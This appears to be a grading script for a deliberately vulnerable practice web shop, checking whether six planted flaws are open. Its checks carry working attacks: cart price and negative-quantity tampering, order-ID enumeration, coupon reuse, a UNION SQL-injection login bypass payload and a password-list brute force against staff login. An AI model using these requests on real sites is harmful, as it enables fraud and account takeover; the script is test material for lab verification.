#!/usr/bin/env python3
import argparse
import json
import re
import sys
import time
import uuid
from urllib.parse import urljoin

import requests

C5_PASSWORD = "checkerpass"
C5_HASH = "$2y$10$zkr0e6Lsme0bkrBVqpOG9.WzH1dYkp7GeLt19.Im8HK8w9X3AIxd."

CHALLENGES = ["c1", "c2", "c3", "c4", "c5", "c6"]
NAMES = {
    "c1": "price manipulation",
    "c2": "negative quantity",
    "c3": "other customers' orders",
    "c4": "coupon reuse",
    "c5": "SQL injection login",
    "c6": "weak staff password",
}


class Shop:
    def __init__(self, base, timeout):
        self.base = base if base.endswith("/") else base + "/"
        self.timeout = timeout

    def url(self, path):
        return urljoin(self.base, path)

    def session(self):
        s = requests.Session()
        s.headers["User-Agent"] = "shop-checker"
        return s

    def register_and_login(self):
        """Create a fresh member and return a logged-in session, or None."""
        s = self.session()
        email = "chk-" + uuid.uuid4().hex[:12] + "@check.local"
        password = "Checker123"
        s.post(self.url("registrtion.php"),
               data={"username": "chk", "email": email, "password": password},
               timeout=self.timeout, allow_redirects=False)
        r = s.post(self.url("member_login.php"),
                   data={"email": email, "password": password, "enter": "1"},
                   timeout=self.timeout, allow_redirects=False)
        if "home.php" in r.headers.get("Location", ""):
            return s
        return None


def grab(text, marker):
    """Return the value printed right after a marker, or None."""
    i = text.find(marker)
    if i == -1:
        return None
    rest = re.sub(r"<[^>]+>", " ", text[i + len(marker):])
    m = re.search(r"([A-Za-z0-9_{}]{4,})", rest)
    return m.group(1) if m else None


def check_c1(shop):
    s = shop.register_and_login()
    if not s:
        return None
    r = s.post(shop.url("products.php"),
               data={"pid": 1, "name": "x", "price": 1, "image": "x.jpg",
                     "qty": 1, "add_to_cart": "1"}, timeout=shop.timeout)
    return grab(r.text, "bonus code:")


def check_c2(shop):
    s = shop.register_and_login()
    if not s:
        return None
    # A high price keeps the C1 condition false, so only C2 can fire.
    r = s.post(shop.url("products.php"),
               data={"pid": 1, "name": "x", "price": 9999999, "image": "x.jpg",
                     "qty": -3, "add_to_cart": "1"}, timeout=shop.timeout)
    return grab(r.text, "bonus code:")


def check_c3(shop):
    s = shop.register_and_login()
    if not s:
        return None
    for oid in range(1, 7):
        r = s.get(shop.url("order.php?id=%d" % oid), timeout=shop.timeout)
        flag = grab(r.text, "Gift message:")
        if flag:
            return flag
    return None


def check_c4(shop):
    s = shop.register_and_login()
    if not s:
        return None
    order = {"name": "chk", "number": "1234567890", "email": "chk@check.local",
             "method": "cash on delivery", "address": "x", "coupon": "WELCOME500",
             "order_btn": "1"}
    add = {"pid": 1, "name": "x", "price": 9999999, "image": "x.jpg",
           "qty": 1, "add_to_cart": "1"}
    s.post(shop.url("products.php"), data=add, timeout=shop.timeout)
    s.post(shop.url("checkout.php"), data=order, timeout=shop.timeout)
    s.post(shop.url("products.php"), data=add, timeout=shop.timeout)
    r = s.post(shop.url("checkout.php"), data=order, timeout=shop.timeout)
    return grab(r.text, "bonus code")


def check_c5(shop):
    s = shop.session()
    payload = "zzz@x' UNION SELECT 4,'vip','" + C5_HASH + "'-- -"
    r = s.post(shop.url("member_login.php"),
               data={"email": payload, "password": C5_PASSWORD, "enter": "1"},
               timeout=shop.timeout, allow_redirects=False)
    if "home.php" not in r.headers.get("Location", ""):
        return None
    r = s.get(shop.url("account.php"), timeout=shop.timeout)
    return grab(r.text, "Note:")


def check_c6(shop, wordlist):
    for pw in wordlist:
        s = shop.session()
        r = s.post(shop.url("dashboard/login.php"),
                   data={"email": "staff@example.com", "password": pw,
                         "login_btn": "1"}, timeout=shop.timeout,
                   allow_redirects=False)
        if "index.php" in r.headers.get("Location", ""):
            page = s.get(shop.url("dashboard/index.php"), timeout=shop.timeout)
            return grab(page.text, "Staff note:")
    return None


CHECKS = {
    "c1": check_c1, "c2": check_c2, "c3": check_c3,
    "c4": check_c4, "c5": check_c5,
}


def load_config(path):
    with open(path) as f:
        cfg = json.load(f)
    if "shop" in cfg and "challenges" in cfg["shop"]:
        cfg = cfg["shop"]
    return cfg["challenges"]


def load_wordlist(path):
    with open(path, encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip()]


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True, help="base URL of the shop, e.g. http://192.168.56.10/")
    ap.add_argument("--config", help="ground-truth JSON (shop_challenges.json or configuration.json)")
    ap.add_argument("--wordlist", default="files/500-worst-passwords.txt",
                    help="password list for the C6 brute force")
    ap.add_argument("--timeout", type=float, default=10.0)
    args = ap.parse_args()

    shop = Shop(args.url, args.timeout)
    truth = load_config(args.config) if args.config else None
    try:
        wordlist = load_wordlist(args.wordlist)
    except OSError:
        wordlist = []
        print("warning: wordlist not found, C6 will be skipped\n")

    found = {}
    for cid in CHALLENGES:
        if cid == "c6":
            found[cid] = check_c6(shop, wordlist)
        else:
            found[cid] = CHECKS[cid](shop)

    print("Target: %s\n" % shop.base)
    failures = 0
    for cid in CHALLENGES:
        flag = found[cid]
        line = "%-3s %-26s " % (cid, NAMES[cid])
        if truth is None:
            line += ("FLAG " + flag) if flag else "no flag"
        else:
            enabled = truth[cid]["enabled"]
            expected = truth[cid]["flag"]
            state = "ON " if enabled else "OFF"
            if enabled and flag == expected:
                line += "%s PASS  flag reached" % state
            elif enabled and flag is None:
                line += "%s FAIL  enabled but no flag retrieved" % state
                failures += 1
            elif enabled:
                line += "%s FAIL  wrong flag: %s" % (state, flag)
                failures += 1
            elif flag is None:
                line += "%s PASS  closed" % state
            else:
                line += "%s FAIL  disabled but leaked: %s" % (state, flag)
                failures += 1
        print(line)

    if truth is None:
        print("\nDiscovery run (no --config): flags shown are what an attacker can reach.")
        return 0
    print("\n%s" % ("ALL CHECKS PASSED" if failures == 0 else "%d CHECK(S) FAILED" % failures))
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
